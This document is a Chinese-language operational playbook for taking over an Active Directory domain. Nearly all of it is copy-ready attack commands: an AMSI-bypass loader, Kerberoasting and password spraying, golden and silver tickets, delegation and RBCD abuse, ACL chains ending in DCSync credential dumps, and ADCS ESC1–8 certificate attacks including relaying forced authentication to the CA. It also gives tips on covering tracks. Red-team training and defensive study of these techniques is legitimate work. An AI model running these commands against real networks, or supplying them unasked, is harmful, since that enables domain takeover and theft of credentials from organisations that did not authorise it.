# AD-ATTACK-CHAIN — 域环境攻击链作战卡

**本卡定位**：起点是一枚普通域账号（或一台已控主机的本地管理员），终点是域控上的 krbtgt hash 与持久化身份。
覆盖侦察采集 → Kerberos 滥用 → 委派 → ACL → ADCS ESC1-8 → 域控接管 → 横向立足 → 检测对照与三条完整路径，每个手法固定给「命令 / 前置 / 判据」三行。
约定：`[DOM]`=域 FQDN（`corp.local`）、`[DC]`=域控 IP、`[USER]`/`[PASS]`=已控低权域账号、`[NTLM]`=32 位 NTLM hash、`[SID]`=`S-1-5-21-x-y-z`、`[CA]`=证书颁发机构名、`[ATT]`=攻击机 IP。默认在 Linux 攻击机执行，标 `[目标]` 的在受害主机执行。

---

## 0. 工具基线与通用前置

```bash
# impacket（绝大多数远程手法依赖）
python3 -m pip install --upgrade impacket
which secretsdump.py GetUserSPNs.py GetNPUsers.py getST.py ticketer.py rbcd.py addcomputer.py dacledit.py owneredit.py printerbug.py
# certipy / netexec / bloodhound
pipx install certipy-ad
pipx install netexec
pipx install bloodhound
# 靶机上用的：SharpHound.exe / Rubeus.exe / PowerView.ps1 / SharpGPOAbuse.exe
```

```bash
# 三连确认：账号活着、SMB 签名状态、LDAP 可读
nxc smb [DC] -u [USER] -p '[PASS]'
nxc ldap [DC] -u [USER] -p '[PASS]' --users
nxc winrm [DC] -u [USER] -p '[PASS]'
```

```bash
# 时间同步（Kerberos 偏差 >5 分钟直接 KRB_AP_ERR_SKEW）
sudo ntpdate -u [DC] || sudo rdate -n [DC]
```

---

## 一、侦察采集

### 1.1 `bloodhound-python` 全量采集（Linux 侧首选）

```bash
bloodhound-python -u '[USER]' -p '[PASS]' -d [DOM] -ns [DC] -dc [DC].corp.local \
  -c All --zip -op /tmp/bh/
```

**前置**：一枚可认证的域账号；LDAP 可读（默认 `Authenticated Users` 能读大部分对象）；DNS 指向域控，否则 `-ns` 与 `-dc` 必须显式给。
**判据**：`/tmp/bh/` 下出现 `*_users.json`、`*_computers.json`、`*_groups.json`、`*_gpos.json`、`*_sessions.json` 五个文件；`users.json` 里 `"enabled":true` 计数 > 0 且 `computers.json` 里有 DC 的 `operatingsystem` 字段 → 采集完整，导入 Neo4j。

### 1.2 `SharpHound.exe` 全量采集（Windows 落地）

```powershell
.\SharpHound.exe -c All,LoggedOn --ZipFileName bh.zip --OutputDirectory C:\ProgramData\
# 绕 AMSI 的反射加载版
[Reflection.Assembly]::Load([Convert]::FromBase64String((Get-Content .\sh.b64 -Raw))); [Sharphound.Program]::Main(@('-c','All','--ZipFileName','bh.zip'))
```

**前置**：域内主机上的任意用户上下文（不需管理员）；`-c LoggedOn` 需要本机管理员或目标主机远程注册表可读。
**判据**：`bh.zip` 生成且体积 > 200KB；解压后 `sessions.json` 非空 → 拿到会话分布图，可直接查「谁在哪些机器上登录」。

### 1.3 `nxc ldap --bloodhound`（不开图形界面直接灌库）

```bash
nxc ldap [DC] -u '[USER]' -p '[PASS]' --bloodhound --collection All --dns-server [DC]
nxc ldap [DC] -u '[USER]' -p '[PASS]' --query "(userAccountControl:1.2.840.113556.1.4.803:=4194304)" "sAMAccountName"
```

**前置**：`nxc` + `bloodhound` 已装；Neo4j 已在 `bolt://127.0.0.1:7687` 起。
**判据**：终端打印 `BloodHound data uploaded`；Neo4j 里 `MATCH (n) RETURN count(n)` 返回 > 1000 节点。第二条 query 返回非空 = 存在 `PASSWD_NOTREQD` 账号。

### 1.4 `enum4linux-ng` （零凭据兜底侦察）

```bash
enum4linux-ng -A [DC] -u '[USER]' -p '[PASS]' -oY /tmp/e4l.yaml
enum4linux-ng -A [DC] -oY /tmp/e4l-null.yaml    # null session
```

**前置**：445/139 可达；null session 或一枚普通账号。
**判据**：YAML 里 `users:` 有 `username` 列表、`groups:` 出现 `Domain Admins` 成员、`password_policy:` 有 `lockout_threshold` → 下一步直接做喷洒前置测算。

### 1.5 DNS 区域传送 + ADIDNS 记录掠夺

```bash
dig axfr @[DC] [DOM]
nxc dns [DC] -u '[USER]' -p '[PASS]' --zone [DOM]
nxc ldap [DC] -u '[USER]' -p '[PASS]' --query "(objectClass=dnsNode)" "dNSHostName" "name"
```

**前置**：区域允许 AXFR（`Allow zone transfers` 勾选到任意服务器）；或账号对 `MicrosoftDNS` 容器有读权限。
**判据**：`dig` 输出 `XFR size: N records`；`dnsNode` 查询返回主机名清单 → 拿到完整资产表与内网命名规律。

### 1.6 BloodHound 五条关键查询（Cypher，直接贴）

```cypher
// Q1 最短路径到 Domain Admins
MATCH p=shortestPath((n {owned:true})-[*1..]->(m:Group {name:"DOMAIN ADMINS@CORP.LOCAL"})) RETURN p

// Q2 Kerberoastable 且高权
MATCH (u:User {hasspn:true}) WHERE NOT u.name STARTS WITH 'KRBTGT'
RETURN u.name, u.serviceprincipalnames, u.admincount ORDER BY u.admincount DESC

// Q3 AS-REP Roastable
MATCH (u:User {dontreqpreauth:true}) RETURN u.name, u.admincount, u.enabled

// Q4 可写 ACL（GenericAll/WriteDacl/WriteOwner/GenericWrite/ForceChangePassword/AddKeyCredentialLink）
MATCH p=(n)-[r:GenericAll|GenericWrite|WriteDacl|WriteOwner|Owns|ForceChangePassword|AddKeyCredentialLink]->(t)
WHERE NOT n.name STARTS WITH 'SYSTEM' RETURN p

// Q5 高权账号会话分布（找横向跳板）
MATCH (c:Computer)-[:HasSession]->(u:User) WHERE u.admincount=true
RETURN c.name, u.name, c.operatingsystem ORDER BY c.name
```

**前置**：采集已导入；`owned:true` 需先用 BloodHound 界面或 `MATCH (n {name:'USER@DOM'}) SET n.owned=true` 标记已控主体。
**判据**：Q1 返回路径长度 ≤ 4 跳即有短链；Q2 有 `admincount=1` 结果 → 直接进第二章 2.1；Q4 返回边数 > 0 → 进第四章；Q5 有 DC 上的高权会话 → 进第七章会话劫持。

---

## 二、Kerberos

### 2.1 Kerberoast（TGS-REP 离线爆破）

```bash
GetUserSPNs.py [DOM]/[USER]:'[PASS]' -dc-ip [DC] -request -outputfile /tmp/kerb.txt
GetUserSPNs.py [DOM]/[USER]:'[PASS]' -dc-ip [DC] -request-user svc_sql -outputfile /tmp/svc_sql.txt
hashcat -m 13100 /tmp/kerb.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
hashcat -m 19700 /tmp/kerb.txt /usr/share/wordlists/rockyou.txt   # 目标仅支持 AES 时
```

**前置**：任意域账号（`Authenticated Users` 默认能请求任意 SPN 的 TGS）；目标 SPN 账号是 User 对象而非 Computer 对象，且 `msDS-SupportedEncryptionTypes` 允许 RC4 则 -m 13100，否则 -m 19700。
**判据**：输出行以 `$krb5tgs$23$*` 或 `$krb5tgs$18$*` 开头；hashcat 收尾打印 `Status...........: Cracked` 并给出明文 → 将该账号当正常凭据灌回 `nxc`。

### 2.2 AS-REP Roasting（无预认证账号）

```bash
GetNPUsers.py [DOM]/ -usersfile /tmp/users.txt -no-pass -dc-ip [DC] -format hashcat -outputfile /tmp/asrep.txt
GetNPUsers.py [DOM]/[USER]:'[PASS]' -dc-ip [DC] -request -outputfile /tmp/asrep2.txt   # 已知账号批量试
hashcat -m 18200 /tmp/asrep.txt /usr/share/wordlists/rockyou.txt
```

**前置**：目标账号 `userAccountControl` 含 `DONT_REQ_PREAUTH`（0x400000）；`-usersfile` 版完全不需要有效凭据。
**判据**：输出 `$krb5asrep$23$user@DOM:...`；`-m 18200` 破出明文。该路径不产生 4768 之外的噪音，单账号单请求。

### 2.3 密码喷洒（先测锁定阈值）

```bash
# 第一步：读域密码策略，绝不跳过
nxc smb [DC] -u '[USER]' -p '[PASS]' --pass-pol
nxc ldap [DC] -u '[USER]' -p '[PASS]' --query "(&(objectClass=domain))" "minPwdLength" "lockoutThreshold" "lockoutDuration"

# 第二步：按阈值算安全间隔，单轮单密码
nxc smb [DC] -u /tmp/users.txt -p 'Summer2025!' --no-bruteforce --continue-on-success -t 4
# 第三步：换季再打，间隔 > lockoutDuration
nxc smb [DC] -u /tmp/users.txt -p 'Corp@2025' --no-bruteforce --continue-on-success -t 4
```

**前置**：用户名单（`enum4linux-ng` / `--users` / LinkedIn 拼名）+ 一条符合 `minPwdLength` 与复杂度策略的候选密码；`lockoutThreshold` 为 0 = 不锁定可放开打，为 3-5 时必须保证 `并发×轮次 < 阈值`。
**判据**：输出行尾出现 `[+]` 且带 `(Pwn3d!)` = 该账号是目标机本地管理员；仅 `[+]` 无 `Pwn3d!` = 普通有效凭据，仍可用于 LDAP/ADCS 枚举。

### 2.4 黄金票据（krbtgt 伪造 TGT）

```bash
ticketer.py -nthash [KRBTGT_NTLM] -domain [DOM] -domain-sid [SID] \
  -groups 512,513,518,519,520 -user-id 500 -duration 10 Administrator
export KRB5CCNAME=/tmp/Administrator.ccache
klist
psexec.py -k -no-pass [DOM]/Administrator@[DC].corp.local
secretsdump.py -k -no-pass [DC].corp.local
```

**前置**：已拿到 krbtgt 的 NTLM hash 与域 SID（来自 DCSync 或 NTDS.dit）；攻击机时间与 DC 偏差 < 5 分钟。
**判据**：`klist` 显示 `krbtgt/[DOM]@[DOM]` 且有效期为你设定的 `-duration`；`psexec.py -k -no-pass` 直接拿到 SYSTEM shell 且不触发 4624 的 NTLM 认证。改密 krbtgt 两次即全链失效。

### 2.5 白银票据（服务账号伪造 ST）

```bash
ticketer.py -nthash [MACHINE_ACCT_NTLM] -domain [DOM] -domain-sid [SID] \
  -spn cifs/[DC].corp.local -user-id 1103 fakeuser
export KRB5CCNAME=/tmp/fakeuser.ccache
smbclient.py -k -no-pass [DOM]/fakeuser@[DC].corp.local
```

**前置**：目标服务的机器账号 hash（本地 SAM 里的 `$MACHINE.ACC`，或 `secretsdump.py -just-dc-user 'DC$'`）；只对票据里写死的 SPN 生效。
**判据**：`smbclient.py -k` 列出共享 = 伪造成功；同一 ccache 打 LDAP/WinRM 报 `KRB_AP_ERR_MODIFIED` = 确认是白银而非黄金（黄金对全域全服务通吃）。

---

## 三、委派

### 3.1 非约束委派（Unconstrained + 强制认证回连）

```bash
# 定位：userAccountControl 含 TRUSTED_FOR_DELEGATION (0x80000 = 524288)
nxc ldap [DC] -u '[USER]' -p '[PASS]' --query "(userAccountControl:1.2.840.113556.1.4.803:=524288)" "sAMAccountName" "objectClass"

# 强制域控回连（两条通道任选）
printerbug.py [DOM]/[USER]:'[PASS]'@[TGT] [ATT]
PetitPotam.py -u '[USER]' -p '[PASS]' -d [DOM] [ATT] [TGT]

# 收 TGT：krbrelayx 监听
krbrelayx.py -hashes :[MACHINE_ACCT_NTLM] -dc-ip [DC]
# 或直接 S4U 拿服务票据
getST.py -spn CIFS/[TGT].[DOM] -impersonate Administrator -dc-ip [DC] '[DOM]/[MACHINE]$':'[MACHINE_ACCT_NTLM]'
```

**前置**：一台 `TRUSTED_FOR_DELEGATION` 的主机（web/打印/SQL 服务器常见），且已控该机器账号 hash；打印后台处理程序（MS-RPRN）或 EFSRPC（PetitPotam）在目标上未打补丁/未禁用。
**判据**：`krbrelayx` 抓到一个 `[DOM]\[DC]$` 的 TGT ccache（PAC 里 `PrimaryGroupID=516`）；或 `getST.py` 输出 `Saving ticket in Administrator@CIFS_....ccache` 且 `secretsdump.py -k -no-pass [TGT]` 成功。

### 3.2 约束委派（S4U2Self + S4U2Proxy）

```bash
# 定位：msDS-AllowedToDelegateTo 非空
nxc ldap [DC] -u '[USER]' -p '[PASS]' --query "(msDS-AllowedToDelegateTo=*)" "sAMAccountName" "msDS-AllowedToDelegateTo" "userAccountControl"

getST.py -spn cifs/[DC].[DOM] -impersonate Administrator -dc-ip [DC] '[DOM]/svc_web':'[PASS]'
export KRB5CCNAME=/tmp/Administrator@cifs_[DC].[DOM]@[DOM].ccache
secretsdump.py -k -no-pass [DC].[DOM]
```

**前置**：账号 `msDS-AllowedToDelegateTo` 里已写死你想要的 SPN；`TRUSTED_TO_AUTH_FOR_DELEGATION`（0x1000000）存在时 S4U2Self 才能拿到可转发的票据，否则只能拿到 `forwardable=false` 的票、S4U2Proxy 会失败。
**判据**：`getST.py` 打印 `Saving ticket in Administrator@cifs_....ccache`；`secretsdump.py -k -no-pass` 返回 `[*] Using the CCACHE file` 并 dump 出域内 hash。若报 `KDC_ERR_BADOPTION` → 该账号没有协议转换权限，改走 3.3。

### 3.3 RBCD（基于资源的约束委派）

```bash
# 造机器账号（默认 MachineAccountQuota=10）
addcomputer.py -computer-name 'FAKE$' -computer-pass 'P@ssw0rd123!' -dc-ip [DC] '[DOM]/[USER]:[PASS]'

# 写目标机器的 msDS-AllowedToActOnBehalfOfOtherIdentity
rbcd.py -action write -delegate 'FAKE$' -dc-ip [DC] '[DOM]/[USER]:[PASS]' -target 'VICTIM$'
rbcd.py -action read -dc-ip [DC] '[DOM]/[USER]:[PASS]' -target 'VICTIM$'

# 兑现：S4U 拿目标机器上的 Administrator 票
getST.py -spn cifs/[VICTIM].[DOM] -impersonate Administrator -dc-ip [DC] '[DOM]/FAKE$':'P@ssw0rd123!'
export KRB5CCNAME=/tmp/Administrator@cifs_[VICTIM].[DOM]@[DOM].ccache
psexec.py -k -no-pass [VICTIM].[DOM]
```

**前置**：对目标 Computer 对象有 `GenericAll` / `GenericWrite` / `WriteDacl` / `WriteProperty`（第四章任一链的产物）；`ms-DS-MachineAccountQuota` > 0 或已有可用机器账号。
**判据**：`rbcd.py -action read` 回显 `msDS-AllowedToActOnBehalfOfOtherIdentity` 里出现 `FAKE$` 的 SID；`getST.py` 成功后 `psexec.py -k` 拿到目标机 SYSTEM。该手法不依赖目标开启任何委派属性，是 ACL 链的标准兑现口。

### 3.4 委派链组合（RBCD → 域控）

```bash
# 1) 用 RBCD 打下第一台服务器，落本地管理员
getST.py -spn cifs/[SRV1].[DOM] -impersonate Administrator -dc-ip [DC] '[DOM]/FAKE$':'P@ssw0rd123!'
# 2) 在该服务器上 dump 本地凭据，找在 DC 有会话/有 ACL 的账号
secretsdump.py -k -no-pass [SRV1].[DOM]
# 3) 若该账号对 DC$ 有 GenericWrite → 对 DC 做 RBCD
rbcd.py -action write -delegate 'FAKE$' -dc-ip [DC] '[DOM]/svc_found:[PASS]' -target 'DC$'
getST.py -spn cifs/[DC].[DOM] -impersonate '[DC]$' -dc-ip [DC] '[DOM]/FAKE$':'P@ssw0rd123!'
secretsdump.py -k -no-pass [DC].[DOM] -just-dc-ntlm
```

**前置**：第一跳已控机器 + 机器账号 hash；第二跳需要目标账号对 DC 对象持有写权限（BloodHound Q4 已确认）。
**判据**：`rbcd.py -action read` 对 `DC$` 回显 `FAKE$`；`getST.py -impersonate '[DC]$'` 拿到 DC 机器票 → 直接 DCSync。这条链全程无 4769 之外的 Kerberos 异常，且不需要域管组。

---

## 四、ACL 滥用

### 4.1 六种权限的读取与写入命令对照

```bash
# 读：谁对目标有什么权限
dacledit.py -action read -target 'CN=Victim,CN=Users,DC=corp,DC=local' -dc-ip [DC] '[DOM]/[USER]:[PASS]'
dacledit.py -action read -target-dn 'DC=corp,DC=local' -dc-ip [DC] '[DOM]/[USER]:[PASS]'

# GenericAll → 全权（改密/写 SPN/写 RBCD 都行）
dacledit.py -action write -rights FullControl -principal '[USER]' -target 'CN=Victim,CN=Users,DC=corp,DC=local' -dc-ip [DC] '[DOM]/[USER]:[PASS]'
# GenericWrite → 写属性（targeted kerberoast / logon script / RBCD）
dacledit.py -action write -rights WriteProperty -principal '[USER]' -target 'CN=Victim,...' -dc-ip [DC] '[DOM]/[USER]:[PASS]'
# WriteDacl → 改 DACL（给自己加 DCSync）
dacledit.py -action write -rights WriteDacl -principal '[USER]' -target-dn 'DC=corp,DC=local' -dc-ip [DC] '[DOM]/[USER]:[PASS]'
# WriteOwner → 改属主
owneredit.py -action write -new-owner '[USER]' -target 'CN=Victim,CN=Users,DC=corp,DC=local' -dc-ip [DC] '[DOM]/[USER]:[PASS]'
# ForceChangePassword → 直接重置密码（不走 ACL 写，走 MS-SAMR）
rpcclient -U '[DOM]/[USER]%[PASS]' [DC] -c 'setuserinfo2 victim 23 NewP@ss123!'
# AllExtendedRights → 含 ForceChangePassword + 读 LAPS + 用户对象上的一切扩展权
dacledit.py -action write -rights ExtendedRight -principal '[USER]' -target 'CN=Victim,...' -dc-ip [DC] '[DOM]/[USER]:[PASS]'
```

**前置**：对目标对象持有对应 `WriteDacl` / `WriteOwner` / `GenericAll`；`dacledit.py` 走 LDAP，需 389/636 可达；`rpcclient` 改密需 445 + SAMR。
**判据**：`dacledit.py -action read` 复查时目标 DACL 出现 `[USER] Allow <Right>` 条目；`rpcclient` 返回 `result was NT_STATUS_OK`。PowerView 等价写法：`Add-DomainObjectAcl -TargetIdentity 'CN=Victim,...' -PrincipalIdentity [USER] -Rights All`。

### 4.2 链 A：WriteDacl on 域对象 → DCSync

```bash
# 1) 确认有 WriteDacl
dacledit.py -action read -target-dn 'DC=corp,DC=local' -dc-ip [DC] '[DOM]/[USER]:[PASS]' | grep -i writedacl
# 2) 给自己加复制权限
dacledit.py -action write -rights DCSync -principal '[USER]' -target-dn 'DC=corp,DC=local' -dc-ip [DC] '[DOM]/[USER]:[PASS]'
# 3) 兑现
secretsdump.py -just-dc-ntlm '[DOM]/[USER]:[PASS]'@[DC]
```

**前置**：对域根 `DC=corp,DC=local` 有 `WriteDacl`（BloodHound 里常见于 `Account Operators` 错配、`Domain Controllers` 组继承）。
**判据**：第 3 步输出 `[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)` 并列出 `krbtgt:502:aad3b435...`；改 DACL 会写 5136 事件，`ObjectDN` 为域根。

### 4.3 链 B：GenericAll on User → 改密接管

```bash
# 路径一：直接改密（最省事，代价是目标察觉）
rpcclient -U '[DOM]/[USER]%[PASS]' [DC] -c 'setuserinfo2 svc_admin 23 P@ssw0rd_2025!'
# 路径二：targeted kerberoast（不改密，写 SPN 后 roast）
Set-DomainObject -Identity svc_admin -Set @{serviceprincipalname='fake/svc'}   # PowerView
GetUserSPNs.py [DOM]/[USER]:'[PASS]' -dc-ip [DC] -request-user svc_admin -outputfile /tmp/t.txt
hashcat -m 13100 /tmp/t.txt /usr/share/wordlists/rockyou.txt
# 路径三：写 login script（用户下次登录即执行）
Set-DomainObject -Identity svc_admin -Set @{scriptpath='\\[ATT]\share\a.bat'}
```

**前置**：对 User 对象有 `GenericAll`（即 `GenericWrite` + `ExtendedRight` 全套）；路径三还需目标可访问的攻击机 SMB 共享。
**判据**：路径一 `nxc smb [DC] -u svc_admin -p 'P@ssw0rd_2025!'` 返回 `[+]`；路径二 hashcat `Cracked`；路径三目标主机 4624 登录后出现 `cmd.exe /c \\[ATT]\share\a.bat` 进程。

### 4.4 链 C：GenericAll on Computer → RBCD

```bash
# 1) 确认对目标机器有 GenericAll
dacledit.py -action read -target 'CN=SRV01,OU=Servers,DC=corp,DC=local' -dc-ip [DC] '[DOM]/[USER]:[PASS]' | grep -i genericall
# 2) 造机器账号
addcomputer.py -computer-name 'EVIL$' -computer-pass 'P@ssw0rd123!' -dc-ip [DC] '[DOM]/[USER]:[PASS]'
# 3) 写 RBCD 并兑现
rbcd.py -action write -delegate 'EVIL$' -dc-ip [DC] '[DOM]/[USER]:[PASS]' -target 'SRV01$'
getST.py -spn cifs/SRV01.[DOM] -impersonate Administrator -dc-ip [DC] '[DOM]/EVIL$':'P@ssw0rd123!'
export KRB5CCNAME=/tmp/Administrator@cifs_SRV01.[DOM]@[DOM].ccache
psexec.py -k -no-pass Administrator@SRV01.[DOM]
```

**前置**：`GenericAll` 或 `GenericWrite`（后者足够写 `msDS-AllowedToActOnBehalfOfOtherIdentity`）；`ms-DS-MachineAccountQuota` > 0。
**判据**：`rbcd.py -action read -target 'SRV01$'` 回显 `EVIL$` 的 SID；`psexec.py -k -no-pass` 返回 `NT AUTHORITY\SYSTEM`。写 RBCD 属性产生 4741（造机器账号）+ 5136（属性变更）。

### 4.5 链 D：WriteOwner → 全权接管

```bash
# 1) 改属主到自己
owneredit.py -action write -new-owner '[USER]' -target 'CN=Target,OU=Tier0,DC=corp,DC=local' -dc-ip [DC] '[DOM]/[USER]:[PASS]'
# 2) 属主天然有 WriteDacl，给自己加 FullControl
dacledit.py -action write -rights FullControl -principal '[USER]' -target 'CN=Target,OU=Tier0,DC=corp,DC=local' -dc-ip [DC] '[DOM]/[USER]:[PASS]'
# 3) 目标若是用户 → 改密；若是组 → 加自己进去
net rpc group addmem "Domain Admins" "[USER]" -U '[DOM]/[USER]%[PASS]' -S [DC]
# 4) 若目标是域根 → DCSync
secretsdump.py -just-dc-ntlm '[DOM]/[USER]:[PASS]'@[DC]
```

**前置**：目标对象 DACL 里你对它有 `WriteOwner`（或被 `Owns` 边指向）；改属主后需重新绑定 LDAP 会话才能生效（`owneredit.py` 已处理）。
**判据**：`owneredit.py -action read` 显示 `Owner: [DOM]\[USER]`；`dacledit.py -action read` 出现 `FullControl`；`net rpc group addmem` 返回 `Success` 后重新 `nxc smb [DC]` 显示 `(Pwn3d!)`。

---

## 五、ADCS ESC1-8

### 5.0 枚举（所有 ESC 的共同入口）

```bash
certipy find -u '[USER]@[DOM]' -p '[PASS]' -dc-ip [DC] -vulnerable -stdout
certipy find -u '[USER]@[DOM]' -p '[PASS]' -dc-ip [DC] -vulnerable -json -output /tmp/adcs
nxc ldap [DC] -u '[USER]' -p '[PASS]' -M adcs
```

**前置**：域内任意账号即可（`Cert Publishers` 与 `Enterprise Read-Only Domain Controllers` 之外的普通用户能读 CA 与模板对象）；389/135/445 可达，`certsrv` 的 80/443 可达。
**判据**：`certipy` 输出 `[!] Vulnerabilities` 段落并列出 `ESC1 : ...` 到 `ESC8 : ...` 的模板/CA 名；`-json` 生成 `*_Certipy.json` 里 `"Enabled": true` 的模板带 `"Enrollee Supplies Subject": true` = ESC1 候选。

### 5.1 ESC1（模板允许自定义 SAN + 低权可注册）

```bash
certipy req -u '[USER]@[DOM]' -p '[PASS]' -ca '[CA]' -template '[VULN-TEMPLATE]' \
  -upn 'administrator@[DOM]' -dc-ip [DC]
certipy auth -pfx administrator.pfx -dc-ip [DC] -domain [DOM]
```

**前置**：模板 `EnrolleeSuppliesSubject = true` 且 `Client Authentication` EKU 存在，`Enrollment Rights` 含 `Domain Users` 或 `Authenticated Users`；CA 未强制 `CA certificate manager approval`。
**判据**：`certipy req` 输出 `[*] Got certificate with UPN 'administrator@[DOM]'`；`certipy auth` 返回 `[*] Got TGT` 并打印 `NT Hash` → 直接把 hash 灌 `nxc smb [DC] -H`。

### 5.2 ESC2（Any Purpose EKU / 无 EKU 模板）

```bash
# 枚举时看 "Any Purpose: True"
certipy req -u '[USER]@[DOM]' -p '[PASS]' -ca '[CA]' -template '[ESC2-TEMPLATE]' -dc-ip [DC]
# 拿到的证书可用于任意用途，配合 ESC3 做代理，或直接 schannel 认证
certipy auth -pfx user.pfx -dc-ip [DC]
# 若模板同时允许 SAN（ESC1+ESC2 叠加）→ 一次成域管
certipy req -u '[USER]@[DOM]' -p '[PASS]' -ca '[CA]' -template '[ESC2-TEMPLATE]' -upn 'administrator@[DOM]' -dc-ip [DC]
```

**前置**：模板 EKU 含 `Any Purpose (1.3.6.1.4.1.311.10.3.4)` 或 EKU 为空（`SubCA` 类），且低权可注册。
**判据**：`certipy find` 该模板 `Extended Key Usage: Any Purpose`；请求成功即拿到一张可做客户端认证的证书；`certipy auth` 出 TGT。

### 5.3 ESC3（注册代理 / Enrollment Agent）

```bash
# 1) 申请注册代理证书
certipy req -u '[USER]@[DOM]' -p '[PASS]' -ca '[CA]' -template 'EnrollmentAgent' -dc-ip [DC]
# 2) 用代理证书替管理员申请证书（S4U 思路）
certipy req -u '[USER]@[DOM]' -p '[PASS]' -ca '[CA]' -template 'User' \
  -on-behalf-of '[DOM]\administrator' -pfx user.pfx -dc-ip [DC]
# 3) 兑现
certipy auth -pfx administrator.pfx -dc-ip [DC]
```

**前置**：存在 `Certificate Request Agent` EKU 的模板且低权可注册（第 1 步）；目标模板（如 `User`）的 `Application Policy` 允许注册代理（`Authorized Signatures = 1`，第 2 步）。
**判据**：第 2 步输出 `[*] Got certificate with UPN 'administrator@[DOM]'` 且证书 `Subject` 是 administrator；`certipy auth` 出 TGT 与 NT hash。

### 5.4 ESC4（模板对象 ACL 可写）

```bash
# 1) 备份原配置
certipy template -u '[USER]@[DOM]' -p '[PASS]' -template '[TEMPLATE]' -save-old -dc-ip [DC]
# 2) 覆写成 ESC1 形态（开启 SAN + 放开注册权限 + Client Auth EKU）
certipy template -u '[USER]@[DOM]' -p '[PASS]' -template '[TEMPLATE]' -write-default-configuration -dc-ip [DC]
# 3) 按 ESC1 打
certipy req -u '[USER]@[DOM]' -p '[PASS]' -ca '[CA]' -template '[TEMPLATE]' -upn 'administrator@[DOM]' -dc-ip [DC]
certipy auth -pfx administrator.pfx -dc-ip [DC]
# 4) 还原，抹掉痕迹
certipy template -u '[USER]@[DOM]' -p '[PASS]' -template '[TEMPLATE]' -configuration '[TEMPLATE].json' -dc-ip [DC]
```

**前置**：对 `pKICertificateTemplate` 对象有 `GenericAll` / `GenericWrite` / `WriteDacl` / `WriteOwner`（BloodHound 里出现在 `CN=Certificate Templates,CN=Public Key Services,...`）。
**判据**：第 1 步生成 `[TEMPLATE].json` 备份；第 2 步 `certipy template` 回显 `[*] Successfully wrote ... configuration`；第 3 步出证；第 4 步还原后再 `certipy find` 该模板不再列为 vulnerable。模板变更产生 4899/4900（CA 配置）与目录服务的 5136。

### 5.5 ESC6（CA 开启 EDITF_ATTRIBUTESUBJECTALTNAME2）

```bash
# 枚举确认：CA 的 Flags 含 EDITF_ATTRIBUTESUBJECTALTNAME2 (0x00040000)
certipy find -u '[USER]@[DOM]' -p '[PASS]' -dc-ip [DC] -vulnerable -stdout | grep -i EDITF_ATTRIBUTESUBJECTALTNAME2
# 用任意可注册模板 + 自定义 SAN
certipy req -u '[USER]@[DOM]' -p '[PASS]' -ca '[CA]' -template 'User' \
  -upn 'administrator@[DOM]' -dc-ip [DC]
# 新版补丁后需再带 dNSName 一起写（CVE-2022-26923 后的强校验绕过）
certipy req -u '[USER]@[DOM]' -p '[PASS]' -ca '[CA]' -template 'User' \
  -upn 'administrator@[DOM]' -dns '[DC].[DOM]' -dc-ip [DC]
certipy auth -pfx administrator.pfx -dc-ip [DC]
```

**前置**：CA 注册表 `HKLM\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\[CA]\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy\EditFlags` 含 `0x40000`；任意低权可注册模板。
**判据**：`certipy req` 出证且 `Subject Alternative Name` 里是你写的 administrator UPN；`certipy auth` 出 TGT。这条不依赖模板配置，只依赖 CA 全局标志，改模板无效。

### 5.6 ESC7（CA 管理权限错配）

```bash
# 1) 确认你对 CA 有 ManageCA / ManageCertificates
certipy find -u '[USER]@[DOM]' -p '[PASS]' -dc-ip [DC] -vulnerable -stdout | grep -iE 'ManageCA|ManageCertificates'
# 2) 把自己加成 CA 管理员
certipy ca -u '[USER]@[DOM]' -p '[PASS]' -ca '[CA]' -add-officer '[USER]' -dc-ip [DC]
# 3) 启用 SubCA 模板（默认禁用，但可被 ManageCA 打开）
certipy ca -u '[USER]@[DOM]' -p '[PASS]' -ca '[CA]' -enable-template 'SubCA' -dc-ip [DC]
# 4) 用 SubCA 申请任意 UPN 的证书 → 请求会 pending
certipy req -u '[USER]@[DOM]' -p '[PASS]' -ca '[CA]' -template 'SubCA' -upn 'administrator@[DOM]' -dc-ip [DC]
# 5) 以 CA 管理员身份批准并取回
certipy ca -u '[USER]@[DOM]' -p '[PASS]' -ca '[CA]' -issue-request [REQ-ID] -dc-ip [DC]
certipy req -u '[USER]@[DOM]' -p '[PASS]' -ca '[CA]' -retrieve [REQ-ID] -dc-ip [DC]
certipy auth -pfx administrator.pfx -dc-ip [DC]
```

**前置**：账号在 CA 对象 DACL 上有 `ManageCA` 或 `ManageCertificates`（常见于 `Enterprise Admins` 之外的委派错配）。
**判据**：第 2 步回显 `[*] Added officer`；第 3 步 `[*] Enabled template SubCA`；第 5 步 `[*] Issued certificate` 后 `-retrieve` 落盘 pfx，`certipy auth` 出 TGT。

### 5.7 ESC8（HTTP 端点 NTLM 中继到 CA）

```bash
# 1) 起中继器，目标指向 CA 的 Web 注册接口
certipy relay -target 'http://[CA].[DOM]/certsrv/certfnsh.asp' -template 'DomainController' -ca '[CA]'
# 2) 另一终端强制域控机器账号认证过来
PetitPotam.py -u '[USER]' -p '[PASS]' -d [DOM] [ATT] [DC]
# 或用打印机通道
printerbug.py [DOM]/[USER]:'[PASS]'@[DC] [ATT]
# 3) 中继成功后拿到 DC$ 证书，换 TGT 再 DCSync
certipy auth -pfx dc.pfx -dc-ip [DC] -domain [DOM]
secretsdump.py -just-dc-ntlm '[DOM]/DC$@[DC]' -hashes :[DC_ACCT_NTLM]
```

**前置**：CA 上 `certsrv` 的 HTTP 端点未启用 `Extended Protection for Authentication`（EPA）且未强制 HTTPS；SMB 签名关闭或走 HTTP 通道（SMB 中继需签名关闭，HTTP 不需要）；目标机器账号能被强制认证。
**判据**：`certipy relay` 打印 `[*] Got certificate for 'DC$'`；`certipy auth -pfx dc.pfx` 返回 `[*] Got TGT` 与 `NT Hash`。中继到 CA 会写 4886/4887。

### 5.8 收尾：证书换 TGT 与 NT hash

```bash
certipy auth -pfx administrator.pfx -dc-ip [DC] -domain [DOM] -username administrator
# 输出字段：[*] Got TGT / [*] Got hash for 'administrator@[DOM]': aad3b435b51404eeaad3b435b51404ee:[NT_HASH]
export KRB5CCNAME=/tmp/administrator.ccache
secretsdump.py -k -no-pass [DC].[DOM] -just-dc-ntlm
```

**前置**：pfx 内含 `Client Authentication` EKU 的证书 + 私钥；`certipy auth` 走 PKINIT，需要 DC 的 88 端口与正确的 `-dc-ip`。
